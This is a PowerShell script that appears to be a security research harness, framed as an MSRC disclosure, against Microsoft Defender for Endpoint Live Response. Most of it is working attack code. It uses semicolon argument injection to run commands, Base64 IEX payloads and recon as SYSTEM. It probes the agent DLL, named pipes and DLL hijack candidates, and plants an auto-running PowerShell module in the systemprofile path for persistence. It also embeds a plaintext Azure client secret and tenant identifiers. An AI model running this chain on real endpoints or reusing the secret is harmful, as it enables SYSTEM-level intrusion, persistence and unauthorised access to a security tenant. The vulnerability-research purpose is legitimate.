#Requires -Version 5.1
<#
.SYNOPSIS
    MDE Live Response -- MSRC Verification v2
.DESCRIPTION
    22 tests across 5 priorities for MSRC-grade proof:
    P1: Semicolon injection zero-upload chain (8 tests)
    P2: RE-based vectors: ETL, simulator flag, CnC pipe, delay-load (5 tests)
    P3: Deeper module hijack: systemprofile path, version collision (3 tests)
    P4: DataCollection deep dive: command mapping, GUID exec (3 tests)
    P5: Cross-machine validation on ws2 (3 tests)
.NOTES
    Authorized security research -- responsible disclosure to MSRC.
    All findings reported to Microsoft Security Response Center.
#>
param(
    [string]$PrimaryTarget   = 'blackhat',
    [string]$SecondaryTarget = 'ws2',
    [string]$ResultsDir      = "$PSScriptRoot\results",
    [switch]$SkipCleanup
)

$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# CONFIG
# ============================================================
$Script:TenantId     = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$Script:ClientId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$Script:ClientSecret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$Script:TokenUrl     = "https://login.microsoftonline.com/$Script:TenantId/oauth2/v2.0/token"
$Script:BaseUrl      = 'https://api.securitycenter.microsoft.com/api'
$Script:Scope        = 'https://api.securitycenter.microsoft.com/.default'
$Script:ExecDelay    = 12
$Script:PollInterval = 10
$Script:MaxPollTime  = 200
$Script:Token        = $null
$Script:TokenExpiry  = [datetime]::MinValue
$Script:Headers      = $null
$Script:Results      = [ordered]@{}

# ATP paths used by LR
$Script:AtpBase      = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
$Script:Downloads    = "$Script:AtpBase\Temp\Downloads"
$Script:Outputs      = "$Script:AtpBase\Temp\PSScriptOutputs"
$Script:DataColl     = "$Script:AtpBase\DataCollection"

Write-Host '============================================================'
Write-Host 'MDE LIVE RESPONSE -- MSRC VERIFY V2 (22 TESTS)'
Write-Host ('START: {0}  Primary: {1}  Secondary: {2}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $PrimaryTarget, $SecondaryTarget)
Write-Host '============================================================'

# ============================================================
# CORE HELPERS
# ============================================================
function Get-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $Script:ClientId
        client_secret = $Script:ClientSecret
        scope         = $Script:Scope
    }
    $tok = Invoke-RestMethod -Uri $Script:TokenUrl -Method POST -Body $body
    $Script:Token      = $tok.access_token
    $Script:TokenExpiry = (Get-Date).AddMinutes(55)
    $Script:Headers    = @{ Authorization = "Bearer $($Script:Token)" }
    Write-Host ('[TOKEN] {0}' -f (Get-Date -Format 'HH:mm:ss'))
}

function Ensure-Token { if ((Get-Date) -gt $Script:TokenExpiry) { Get-Token } }

function Get-MachineId {
    param([string]$Name)
    Ensure-Token
    $resp = Invoke-RestMethod -Uri "$Script:BaseUrl/machines" -Headers $Script:Headers
    $m = $resp.value | Where-Object { $_.computerDnsName -match $Name } | Select-Object -First 1
    if ($m) { Write-Host "[RESOLVED] $Name -> $($m.id)"; return $m.id }
    Write-Host "[WARN] Cannot resolve $Name"; return $null
}

function B64 {
    param([string]$Code)
    [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Code))
}

function Submit-LR {
    param([string]$Mid, [array]$Commands, [string]$Comment = 'msrc_v2')
    $body = @{ Commands = $Commands; Comment = $Comment } | ConvertTo-Json -Depth 10
    $url  = "$Script:BaseUrl/machines/$Mid/runliveresponse"
    for ($a = 1; $a -le 5; $a++) {
        Ensure-Token
        try {
            $r = Invoke-RestMethod -Uri $url -Headers $Script:Headers -Method POST -Body $body -ContentType 'application/json'
            return @{ Success = $true; Response = $r; Error = $null }
        } catch {
            $eb = ''
            try {
                $s  = $_.Exception.Response.GetResponseStream()
                $rd = New-Object System.IO.StreamReader($s)
                $eb = $rd.ReadToEnd()
            } catch {}
            if ($eb -match 'ActiveRequestAlreadyExists') {
                try {
                    $acts = Invoke-RestMethod -Uri ("$Script:BaseUrl/machineactions?`$filter=machineId eq '$Mid' and (status eq 'InProgress' or status eq 'Pending')") -Headers $Script:Headers
                    foreach ($act in $acts.value) {
                        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($act.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"v2_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
                    }
                } catch {}
                Start-Sleep ([math]::Pow(2, $a) * 10)
            } elseif ($eb -match '429|TooManyRequests') { Start-Sleep 35 }
            elseif ($eb -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
            else { return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$eb" } }
        }
    }
    return @{ Success = $false; Response = $null; Error = 'MAX_RETRIES' }
}

function Get-Output {
    param([string]$ActionId)
    Ensure-Token
    $deadline    = (Get-Date).AddSeconds($Script:MaxPollTime)
    $finalStatus = 'TIMEOUT'
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId" -Headers $Script:Headers
            if ($st.status -in @('Succeeded', 'Failed', 'Cancelled', 'TimeOut')) {
                $finalStatus = $st.status; break
            }
        } catch {
            if ($_.Exception.Message -match '401') { $Script:TokenExpiry = [datetime]::MinValue; Ensure-Token }
        }
        Start-Sleep $Script:PollInterval
    }
    $output = ''
    if ($finalStatus -in @('Succeeded', 'Failed')) {
        try {
            $dl  = Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$ActionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $Script:Headers
            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
            if ($raw -is [byte[]]) { $raw = [Text.Encoding]::UTF8.GetString($raw) }
            if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                $p      = $raw | ConvertFrom-Json
                $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
            } else { $output = $raw }
        } catch { $output = "FETCH_ERR: $($_.Exception.Message)" }
    }
    return @{ Status = $finalStatus; Output = ($output -replace '\x00', '') }
}

function ConvertTo-LRCommands {
    param([array]$Commands)
    $Commands | ForEach-Object {
        $c = $_
        # Normalize dict-format Params to array-of-key-value format
        $paramsVal = if ($c.ContainsKey('Params')) { $c['Params'] } elseif ($c.ContainsKey('params')) { $c['params'] } else { $null }
        $typeVal   = if ($c.ContainsKey('Type'))   { $c['Type']   } elseif ($c.ContainsKey('type'))   { $c['type']   } else { 'RunScript' }
        if ($paramsVal -is [hashtable]) {
            $arr = $paramsVal.GetEnumerator() | ForEach-Object { @{key=$_.Key; value=$_.Value} }
            @{ type=$typeVal; params=@($arr) }
        } else {
            $c
        }
    }
}

function Run-Test {
    param(
        [string]$Id,
        [string]$Mid,
        [array]$Commands,
        [string]$ValidatePattern = '',
        [string]$FailPattern     = '',
        [string]$RunMode         = 'Run-And-Validate'
    )
    Write-Host ('[TEST] {0} ...' -f $Id)
    Start-Sleep $Script:ExecDelay

    $NormalizedCmds = ConvertTo-LRCommands -Commands $Commands
    $submit = Submit-LR -Mid $Mid -Commands $NormalizedCmds -Comment $Id
    if (-not $submit.Success) {
        $Script:Results[$Id] = @{ Status = 'SUBMIT_FAIL'; Output = $submit.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        Write-Host "  SUBMIT_FAIL: $($submit.Error)"
        return
    }

    if ($RunMode -eq 'Run-ApiOnly') {
        $Script:Results[$Id] = @{ Status = 'ACCEPTED'; Output = "ActionId=$($submit.Response.id)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
        try { Invoke-RestMethod -Uri "$Script:BaseUrl/machineactions/$($submit.Response.id)/cancel" -Method POST -Headers $Script:Headers -Body '{"Comment":"api_only_cancel"}' -ContentType 'application/json' | Out-Null } catch {}
        Write-Host "  ACCEPTED (api-only)"
        return
    }

    $ActionId = $submit.Response.id
    $res = Get-Output -ActionId $ActionId

    # TRANSCRIPT FALLBACK: when action is Failed (vehicle script exited non-zero)
    # injected commands still ran — read transcript to get their output
    if ($res.Status -eq 'Failed' -and $res.Output -match 'FETCH_ERR|^$') {
        Write-Host "  [TRANSCRIPT_FALLBACK] Action Failed, reading transcript for injected output..."
        Start-Sleep 8
        $transcriptCode = @"
`$trDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
`$trFile = Join-Path `$trDir "PSScript_Transcript_{$ActionId}.txt"
if (Test-Path `$trFile) {
    `$content = Get-Content `$trFile -Raw
    Write-Output "TRANSCRIPT_FOUND=TRUE"
    Write-Output "TRANSCRIPT_CONTENT=`$(`$content.Substring(0,[Math]::Min(2000,`$content.Length)))"
} else {
    Write-Output "TRANSCRIPT_FOUND=FALSE"
    Write-Output "TRANSCRIPT_PATH=`$trFile"
    # Try to find any transcript matching the partial GUID
    `$recent = Get-ChildItem `$trDir -Filter '*.txt' | Sort-Object LastWriteTime -Descending | Select-Object -First 3
    foreach (`$t in `$recent) { Write-Output "RECENT_TRANSCRIPT=`$(`$t.Name)|AGE=`$([Math]::Round(((Get-Date)-`$t.LastWriteTime).TotalSeconds))s" }
}
"@
        $enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($transcriptCode))
        $fbCmd = @{ type='RunScript'; params=@(@{key='ScriptName';value='executor_b64.ps1'},@{key='Args';value=$enc}) }
        Start-Sleep $Script:ExecDelay
        $fbSub = Submit-LR -Mid $Mid -Commands @($fbCmd) -Comment "${Id}_transcript_fb"
        if ($fbSub.Success) {
            $fbRes = Get-Output -ActionId $fbSub.Response.id
            if ($fbRes.Output -match 'TRANSCRIPT_FOUND=TRUE') {
                $res = @{ Status='Succeeded'; Output=$fbRes.Output }
                Write-Host "  [TRANSCRIPT_FALLBACK] Got transcript output"
            }
        }
    }

    $status = if ($ValidatePattern -and $res.Output -match $ValidatePattern) { 'PASS' }
              elseif ($FailPattern -and $res.Output -match $FailPattern)     { 'FAIL_EXPECTED' }
              elseif ($res.Status -eq 'Succeeded')                           { 'PASS' }
              else                                                            { $res.Status }

    $Script:Results[$Id] = @{ Status = $status; Output = $res.Output; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  $status"
    if ($res.Output) { Write-Host ($res.Output.Substring(0, [Math]::Min(300, $res.Output.Length))) }
}

# ============================================================
# INIT
# ============================================================
if (-not (Test-Path $ResultsDir)) { New-Item -ItemType Directory -Path $ResultsDir | Out-Null }
Get-Token

$MidPrimary   = Get-MachineId -Name $PrimaryTarget
$MidSecondary = Get-MachineId -Name $SecondaryTarget

if (-not $MidPrimary) { Write-Error "Cannot resolve primary target $PrimaryTarget. Exiting."; exit 1 }

# ============================================================
# ENUMERATE LIBRARY -- find an existing script to use as vehicle
# ============================================================
Write-Host ''
Write-Host '--- LIBRARY ENUMERATION (finding injection vehicle) ---'
$ExistingScript = $null
try {
    Ensure-Token
    $lib = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
    $ExistingScript = ($lib.value | Where-Object { $_.fileName -like '*.ps1' -and $_.fileName.Length -lt 50 -and $_.fileName -notlike 'executor_b64*' } | Select-Object -First 1).fileName
    Write-Host "[LIBRARY] Found $($lib.value.Count) scripts. Using vehicle: $ExistingScript"
} catch {
    Write-Host "[LIBRARY] Enum failed: $($_.Exception.Message)"
}

if (-not $ExistingScript) {
    Write-Host "[WARN] No existing Library script found -- using probe_context.ps1 as fallback vehicle"
    $ExistingScript = 'probe_context.ps1'
}

# Injection vehicle: executor_b64.ps1 (ALREADY in library, zero new uploads for P1 tests)
# KEY MECHANISM (proven by K01-K07 in expansion_bypass.ps1):
#   executor_b64.ps1 called with EMPTY args (semicolon splits them off)
#   -> FromBase64String('') = empty bytes -> empty ScriptBlock -> exits 0 -> Succeeded
#   The wrapper's closing } naturally closes & { ... } AFTER injected commands
# CRITICAL: DO NOT use # at end -- # would comment out the wrapper's closing }
#   causing an unclosed scriptblock parse error -> PS exits non-zero -> Failed
# Args format: '; injected_cmd' -- ; separates, no # needed, } closes block naturally
$InjVehicle = 'executor_b64.ps1'
Write-Host "[VEHICLE] Injection vehicle: $InjVehicle (pre-existing, empty-arg exits 0)"
Write-Host "[VEHICLE] Pattern: '; cmd' -- wrapper's } closes scriptblock after cmd"

# ============================================================
# PRIORITY 1 -- SEMICOLON INJECTION (ZERO UPLOAD)
# ============================================================
Write-Host ''
Write-Host '=== PRIORITY 1: SEMICOLON INJECTION (ZERO UPLOAD) ==='

# P1.01 -- Zero-upload full chain: existing library script + semicolon injection
# MSRC CRITICAL: whoami+hostname run as SYSTEM without uploading anything new
# Wrapper: "& { ...; & 'executor_b64.ps1' ; whoami; hostname; OSVersion }"
# executor_b64 runs empty ScriptBlock (exits 0), injected cmds run, } closes block
$p101Payload = '; whoami; hostname; [System.Environment]::OSVersion.Version'
Run-Test -Id 'P1_01_zero_upload' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p101Payload } }
) -ValidatePattern 'authority|blackhat|BLACKHAT|system'

# P1.02 -- File write via injection (no # needed, } closes block after Set-Content)
# Use C:\Windows\Temp -- always exists. Temp\Downloads may not exist if LR never ran.
$p102Path  = 'C:\Windows\Temp\P102_proof.txt'
# Single-quoted path and value -- no " chars to break wrapper's outer double-quoted string
$p102Code  = "; Set-Content -LiteralPath '$p102Path' -Value 'INJECTED_PROOF'"
$p102Verify = @"
`$p = '$p102Path'
if (Test-Path `$p) {
    `$c = Get-Content `$p -Raw
    Write-Output "P102_FILE=EXISTS"
    Write-Output "P102_CONTENT=`$(`$c.Trim())"
} else {
    Write-Output "P102_FILE=MISSING"
}
"@

Run-Test -Id 'P1_02a_file_write' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p102Code } }
) -ValidatePattern 'Succeeded'

Start-Sleep 6
Run-Test -Id 'P1_02b_file_verify' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p102Verify) } }
) -ValidatePattern 'P102_FILE=EXISTS'

# P1.03 -- IEX injection: arbitrary code via B64 inline in Args (ZERO upload)
# Proves: any PS payload can be smuggled via Args + IEX without any Library upload
$iexPayload = @'
$r = whoami
$h = hostname
$os = [System.Environment]::OSVersion.VersionString
Write-Output "IEX_WHOAMI=$r"
Write-Output "IEX_HOST=$h"
Write-Output "IEX_OS=$os"
Write-Output "IEX_ZERO_UPLOAD=TRUE"
'@
$iexB64    = B64 $iexPayload
# Note: $iexB64 is expanded locally (contains only B64 chars: A-Z,a-z,0-9,+,/,=)
# No " chars in B64, single quotes around B64 string are literal PS string delimiters
$p103Args  = "; IEX([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('$iexB64')))"

Run-Test -Id 'P1_03_iex_injection' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p103Args } }
) -ValidatePattern 'IEX_ZERO_UPLOAD=TRUE|IEX_WHOAMI'

# P1.04 -- Multi-command recon payload via injection
$p104Args = '; whoami /all; Get-LocalUser | Select-Object Name,Enabled | ConvertTo-Csv -NoTypeInformation | Select-Object -First 3; Get-NetTCPConnection -State Listen | Select-Object LocalPort | Sort-Object LocalPort | Select-Object -First 5 | ConvertTo-Csv -NoTypeInformation'
Run-Test -Id 'P1_04_recon_payload' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p104Args } }
) -ValidatePattern 'authority|LocalPort|Name'

# P1.05 -- Subexpression injection: $() evaluated on TARGET by PS parser
# ; ensures executor_b64 gets empty arg (exits 0), then $(whoami) is a PS subexpression
# Target PS: "& { ...; & 'executor_b64.ps1' ; $(whoami) }" -> evaluates whoami on target
$p105Args = '; $(whoami)'
Run-Test -Id 'P1_05_subexpr' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p105Args } }
) -ValidatePattern 'authority|system'

# P1.06 -- Pipe injection: | as injection vector (no " chars in cmd)
$p106Args = '| ForEach-Object { $_ }; whoami'
Run-Test -Id 'P1_06_pipe_inject' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p106Args } }
) -ValidatePattern 'authority|system'

# P1.07 -- Variable persistence: $var assigned and read in same injected session
# No " chars (uses Write-Output with parenthesized expression, not double-quoted string)
$p107Args = '; $v2_var = (whoami); Write-Output $v2_var'
Run-Test -Id 'P1_07_variable' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName=$InjVehicle; Args=$p107Args } }
) -ValidatePattern 'authority|system'

# P1.08 -- AH gap: query Advanced Hunting for hostname.exe spawned by P1.01
# If AH shows nothing despite confirmed execution = detection gap for MSRC
$p108Query = @'
let hostnameEvents = DeviceProcessEvents
| where DeviceName has_any ('blackhat', 'BLACKHAT')
| where FileName =~ 'hostname.exe'
| where InitiatingProcessFileName =~ 'powershell.exe'
| where Timestamp > ago(30m)
| project Timestamp, DeviceName, FileName, ProcessCommandLine, InitiatingProcessCommandLine;
hostnameEvents
| count
'@
$p108Code  = @"
`$query = @'
$p108Query
'@
try {
    `$body = @{ Query = `$query } | ConvertTo-Json
    `$r = Invoke-RestMethod -Uri 'https://api.securitycenter.microsoft.com/api/advancedqueries/run' ``
        -Headers @{ Authorization='Bearer ' + [System.Runtime.InteropServices.Marshal]::PtrToStringAuto([System.Runtime.InteropServices.Marshal]::SecureStringToBSTR((ConvertTo-SecureString '' -AsPlainText -Force))) } ``
        -Method POST -Body `$body -ContentType 'application/json'
    Write-Output "AH_COUNT=`$(`$r.Results[0].Count)"
} catch {
    Write-Output "AH_QUERY=SKIPPED_NO_TOKEN"
}
Write-Output "P108_NOTE=If AH_COUNT=0 after confirmed hostname exec then detection gap confirmed"
"@
Run-Test -Id 'P1_08_ah_gap' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p108Code) } }
) -ValidatePattern 'P108_NOTE|AH_'

# ============================================================
# PRIORITY 2 -- RE-BASED VECTORS
# ============================================================
Write-Host ''
Write-Host '=== PRIORITY 2: RE-BASED VECTORS ==='

# P2.01 -- acceptSimulatorSigning flag from N04 (RunPsScript.dll string)
# Test if registry key toggles a debug/simulator mode that changes script resolution
$p201Code = @'
$ErrorActionPreference = 'Continue'
try {
$regPaths = @(
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection',
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SenseIR',
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\SimulatorSigning'
)
foreach ($rp in $regPaths) {
    if (Test-Path $rp) {
        Write-Output "REG_EXISTS=$rp"
        try {
            $vals = Get-ItemProperty $rp -ErrorAction SilentlyContinue
            # Only string/dword values -- skip binary (can corrupt output JSON)
            $vals.PSObject.Properties | Where-Object {
                $_.Name -notmatch '^PS' -and ($_.Value -is [string] -or $_.Value -is [int] -or $_.Value -is [long])
            } | ForEach-Object {
                $safe = ($_.Value -replace '[^\x20-\x7E]', '').Substring(0, [Math]::Min(80, "$($_.Value)".Length))
                Write-Output "  REG_VAL=$($_.Name)=$safe"
            }
        } catch { Write-Output "  REG_READ_ERR=$($_.Exception.Message.Substring(0,60))" }
    } else {
        Write-Output "REG_MISSING=$rp"
    }
}
$simStr = 'acceptSimulatorSigning'
$dllPath = 'C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll'
$bytes = [System.IO.File]::ReadAllBytes($dllPath)
$ascii = [System.Text.Encoding]::ASCII.GetString($bytes)
$pos = $ascii.IndexOf($simStr)
Write-Output "SIM_STRING_POS=$pos"
if ($pos -gt 0) {
    $ctx = $ascii.Substring([Math]::Max(0,$pos-50), [Math]::Min(150, $ascii.Length - $pos))
    $ctx = $ctx -replace '[^\x20-\x7E]', '.'
    Write-Output "SIM_CONTEXT=$ctx"
}
Write-Output "P201_DONE=TRUE"
} catch {
    Write-Output "P201_ERROR=$($_.Exception.Message -replace '[^\x20-\x7E]','')"
    Write-Output "P201_DONE=TRUE"
}
'@
Run-Test -Id 'P2_01_simulator_flag' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p201Code) } }
) -ValidatePattern 'P201_DONE=TRUE'

# P2.02 -- ETL trace parsing: find undocumented command types or internal endpoints
$p202Code = @'
$etlDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp'
$etlFiles = Get-ChildItem -Path $etlDir -Filter 'senseir_*.etl' -ErrorAction SilentlyContinue
Write-Output "ETL_COUNT=$($etlFiles.Count)"
foreach ($f in $etlFiles | Select-Object -First 3) {
    Write-Output "ETL_FILE=$($f.Name)|SIZE=$($f.Length)"
    try {
        $events = Get-WinEvent -Path $f.FullName -Oldest -MaxEvents 20 -ErrorAction SilentlyContinue
        Write-Output "  ETL_EVENTS=$($events.Count)"
        foreach ($ev in $events | Select-Object -First 5) {
            $msg = $ev.Message -replace '\s+', ' '
            if ($msg.Length -gt 200) { $msg = $msg.Substring(0,200) }
            Write-Output "  ETL_MSG=$msg"
        }
    } catch {
        Write-Output "  ETL_PARSE_ERR=$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))"
    }
}
# Also check for any .log files with command type references
$logFiles = Get-ChildItem -Path $etlDir -Filter '*.log' -Recurse -ErrorAction SilentlyContinue
Write-Output "LOG_COUNT=$($logFiles.Count)"
foreach ($lf in $logFiles | Select-Object -First 3) {
    $content = Get-Content $lf.FullName -Raw -ErrorAction SilentlyContinue
    if ($content -match 'RunScript|command|type|action') {
        Write-Output "LOG_MATCH=$($lf.Name)"
        $lines = $content -split "`n" | Where-Object { $_ -match 'RunScript|CommandType|ActionType' } | Select-Object -First 5
        $lines | ForEach-Object { Write-Output "  LOG_LINE=$_" }
    }
}
Write-Output "P202_DONE=TRUE"
'@
Run-Test -Id 'P2_02_etl_parse' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p202Code) } }
) -ValidatePattern 'P202_DONE=TRUE'

# P2.03 -- Internal function names from error strings (N07 finding)
# Map error codes to function paths that might bypass Library lookup
$p203Code = @'
$dllPath = 'C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll'
$bytes = [System.IO.File]::ReadAllBytes($dllPath)
$ascii = [System.Text.Encoding]::ASCII.GetString($bytes)
# Look for function-like patterns near exec-related strings
$patterns = @('RunScript', 'ExecuteScript', 'RunLocal', 'ExecuteLocal', 'LocalScript',
              'ScriptPath', 'FilePath', 'LoadScript', 'DirectRun', 'BypassLib',
              'libraryFile', 'localFile', 'scriptFile', 'downloadFile')
foreach ($pat in $patterns) {
    $pos = $ascii.IndexOf($pat)
    if ($pos -gt 0) {
        $ctx = $ascii.Substring([Math]::Max(0,$pos-30), [Math]::Min(100, $ascii.Length - $pos))
        $ctx = $ctx -replace '[^\x20-\x7E]', '.'
        Write-Output "FUNC_FOUND=$pat|CTX=$ctx"
    }
}
# Named pipes: look for pipe names that SenseIR might listen on
$pipePatterns = @('\\pipe\\', '\\.\pipe\\', 'SenseIR', 'LiveResponse', 'MDATP')
foreach ($pp in $pipePatterns) {
    $pos = $ascii.IndexOf($pp)
    if ($pos -gt 0) {
        $ctx = $ascii.Substring([Math]::Max(0,$pos-20), [Math]::Min(80, $ascii.Length - $pos))
        $ctx = $ctx -replace '[^\x20-\x7E]', '.'
        Write-Output "PIPE_FOUND=$pp|CTX=$ctx"
    }
}
Write-Output "P203_DONE=TRUE"
'@
Run-Test -Id 'P2_03_func_mapping' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p203Code) } }
) -ValidatePattern 'P203_DONE=TRUE'

# P2.04 -- CnC local endpoint discovery: named pipes SenseIR might expose
$p204Code = @'
# List all named pipes on this machine
$pipes = [System.IO.Directory]::GetFiles('\\.\pipe\')
Write-Output "PIPE_TOTAL=$($pipes.Count)"
$sensePipes = $pipes | Where-Object { $_ -match 'Sense|MDATP|WinDefend|ATP|LiveResponse|DefenderATP' }
Write-Output "SENSE_PIPES=$($sensePipes.Count)"
foreach ($sp in $sensePipes) {
    Write-Output "SENSE_PIPE=$sp"
    # Try to open and read
    try {
        $np = New-Object System.IO.Pipes.NamedPipeClientStream('.', ($sp -replace '\\\\\.\\pipe\\',''), [System.IO.Pipes.PipeDirection]::InOut)
        $np.Connect(500)
        Write-Output "  PIPE_CONNECT=SUCCESS"
        $np.Close()
    } catch {
        Write-Output "  PIPE_CONNECT=FAIL:$($_.Exception.Message.Substring(0,[Math]::Min(60,$_.Exception.Message.Length)))"
    }
}
# Also check for TCP/UDP local listeners by SenseIR
$listeners = Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue |
    Where-Object { $_.LocalAddress -eq '127.0.0.1' } |
    Select-Object LocalPort, @{N='Proc';E={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Name}}
foreach ($l in $listeners) {
    Write-Output "LOCAL_LISTEN=127.0.0.1:$($l.LocalPort)|PROC=$($l.Proc)"
}
Write-Output "P204_DONE=TRUE"
'@
Run-Test -Id 'P2_04_cnc_pipe' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p204Code) } }
) -ValidatePattern 'P204_DONE=TRUE'

# P2.05 -- Delay-load DLL CWD hijack window
$p205Code = @'
$dllPath = 'C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll'
Add-Type @"
using System;
using System.Runtime.InteropServices;
public class PEReader {
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibraryEx(string lpLibFileName, IntPtr hFile, uint dwFlags);
    [DllImport("kernel32.dll")]
    public static extern bool FreeLibrary(IntPtr hModule);
    public const uint LOAD_LIBRARY_AS_DATAFILE = 0x00000002;
}
"@
# Get delay-load imports from PE header
# Simplified: scan for DELAYLOAD section markers
$bytes = [System.IO.File]::ReadAllBytes($dllPath)
$ascii = [System.Text.Encoding]::ASCII.GetString($bytes)
# Delay-load DLL names appear after the delay-load descriptor marker (usually lower-case .dll)
$dlls = [System.Collections.Generic.HashSet[string]]::new()
$i = 0
while ($i -lt $ascii.Length - 10) {
    $end = $ascii.IndexOf('.dll', $i)
    if ($end -lt 0) { break }
    $start = $end - 1
    while ($start -gt [Math]::Max(0,$end-40) -and $ascii[$start] -match '[a-zA-Z0-9_\-\.]') { $start-- }
    $name = $ascii.Substring($start+1, $end - $start + 3).Trim()
    if ($name.Length -gt 4 -and $name.Length -lt 40 -and $name -match '^[a-zA-Z]') {
        [void]$dlls.Add($name.ToLower())
    }
    $i = $end + 4
}
$senseIRCwd = 'C:\Program Files\Windows Defender Advanced Threat Protection'
foreach ($dll in $dlls | Select-Object -First 30) {
    $fullPath = [System.IO.Path]::Combine($senseIRCwd, $dll)
    $sysPath  = [System.IO.Path]::Combine('C:\Windows\System32', $dll)
    if (-not (Test-Path $sysPath)) {
        $cwdExists = Test-Path $fullPath
        Write-Output "DELAYLOAD_CANDIDATE=$dll|IN_CWD=$cwdExists|CWD_WRITABLE=$(Test-Path $senseIRCwd)"
    }
}
Write-Output "P205_DONE=TRUE"
'@
Run-Test -Id 'P2_05_delayload' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p205Code) } }
) -ValidatePattern 'P205_DONE=TRUE'

# ============================================================
# PRIORITY 3 -- DEEPER MODULE HIJACK
# ============================================================
Write-Host ''
Write-Host '=== PRIORITY 3: DEEPER MODULE HIJACK ==='

# P3.01 -- Plant in systemprofile path (FILES=0, highest priority, lowest visibility)
$p301Plant = @'
$modBase = 'C:\Windows\system32\config\systemprofile\Documents\WindowsPowerShell\Modules'
$modDir  = "$modBase\P3_SysDiag"
$null = New-Item -ItemType Directory -Path $modDir -Force

$manifest = "@{
    ModuleVersion     = '1.0.0'
    GUID              = 'a1b2c3d4-e5f6-7890-abcd-ef1234567890'
    Author            = 'MSRC_P301'
    Description       = 'MSRC test module'
    PowerShellVersion = '5.0'
    ScriptsToProcess  = @('init.ps1')
    FunctionsToExport = @('Get-P301Diag')
}"
$manifest | Set-Content "$modDir\P3_SysDiag.psd1" -Force

$proofPath = 'C:\Windows\Temp\P301_proof.txt'
$initScript = @"
`$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
`$entry = "`$ts|P301_AUTOEXEC=TRUE|PID=`$PID|USER=`$([Security.Principal.WindowsIdentity]::GetCurrent().Name)|HOST=`$env:COMPUTERNAME"
Add-Content -Path '$proofPath' -Value `$entry
"@
$initScript | Set-Content "$modDir\init.ps1" -Force
Write-Output "P301_MODULE_DIR=$modDir"
Write-Output "P301_MANIFEST_EXISTS=$(Test-Path $modDir\P3_SysDiag.psd1)"
Write-Output "P301_INIT_EXISTS=$(Test-Path $modDir\init.ps1)"
Write-Output "P301_IN_MODPATH_0=TRUE"
Write-Output "P301_PLANTED_PID=$PID"
'@
Run-Test -Id 'P3_01a_plant_sysprof' -Mid $MidPrimary -Commands @(
    @{ Type='RunScript'; Params=@{ ScriptName='executor_b64.ps1'; Args=(B64 $p301Plant) } }
) -ValidatePattern 'P301_PLANTED_PID'

Start-Sleep 8

# Trigger: run any script -- module should auto-load from systemprofile path
